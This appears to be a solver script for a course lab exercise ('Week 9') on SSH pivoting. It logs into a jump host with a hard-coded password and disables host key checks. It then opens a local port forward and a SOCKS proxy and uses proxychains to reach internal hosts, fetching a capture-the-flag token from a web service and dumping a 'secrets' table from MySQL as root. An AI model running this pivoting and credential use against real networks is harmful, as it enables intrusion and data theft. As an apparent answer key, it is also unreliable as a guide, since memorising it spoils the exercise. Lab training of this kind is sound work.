#!/usr/bin/env python3
"""Week 9 solver — SSH local/SOCKS pivoting and flag extraction."""
import json
import re
import socket
import subprocess
import time


def run(cmd, timeout=90):
    p = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
    return p.returncode, p.stdout, p.stderr


def wait_tcp(host, port, timeout=120):
    end = time.time() + timeout
    while time.time() < end:
        try:
            with socket.create_connection((host, port), timeout=2):
                return True
        except OSError:
            time.sleep(2)
    return False


def main():
    wait_tcp("172.23.0.3", 22, 180)
    wait_tcp("172.24.0.5", 3306, 180)
    run(["pkill", "-x", "ssh"])
    out = {}

    rc, d_out, d_err = run(["curl", "--connect-timeout", "3", "-sS", "http://172.24.0.4"])
    out["direct_internal_reachable"] = rc == 0 and len(d_out) > 0
    out["direct_internal_error"] = (d_err or str(rc)).strip()[:200]

    ssh_base = [
        "sshpass", "-p", "jump3r!", "ssh", "-N", "-f",
        "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
    ]

    # Local port forward to internal-web
    run(ssh_base + ["-L", "18080:172.24.0.4:80", "jump@172.23.0.3"])
    time.sleep(2)
    _, page, _ = run(["curl", "-sS", "http://127.0.0.1:18080"])
    m = re.search(r"<title>(.*?)</title>", page, re.S)
    out["local_forward_page_title"] = m.group(1).strip() if m else ""
    out["local_forward_page_reachable"] = "INTERNAL CORP PORTAL" in page

    # Dynamic SOCKS proxy on 1080 (proxychains is preconfigured for it)
    run(ssh_base + ["-D", "1080", "jump@172.23.0.3"])
    time.sleep(2)
    _, flag_out, flag_err = run(["proxychains", "curl", "-sS", "http://172.24.0.6:8080"], timeout=40)
    mflag = re.search(r"FLAG\{[^}]+\}", flag_out)
    out["flag_via_socks"] = mflag.group(0) if mflag else ""
    out["proxychains_curl_output"] = flag_out.strip()[:200]

    _, db_out, db_err = run(
        ["proxychains", "mysql", "--skip-ssl", "-h", "172.24.0.5", "-u", "root", "-pint3rnal",
         "-N", "-B", "-e", "SHOW DATABASES; SELECT note FROM corpdb.secrets;"],
        timeout=60,
    )
    out["proxychains_mysql_output"] = [x for x in db_out.splitlines() if x.strip()]
    mbonus = re.search(r"FLAG\{[^}]+\}", db_out)
    out["bonus_flag"] = mbonus.group(0) if mbonus else ""
    if db_err.strip():
        out["proxychains_mysql_stderr"] = db_err.strip()[:300]

    # Reverse-forward shape is demonstrated in the guide; no long-lived listener.
    run(["pkill", "-x", "ssh"])
    print(json.dumps(out, indent=2))


if __name__ == "__main__":
    main()
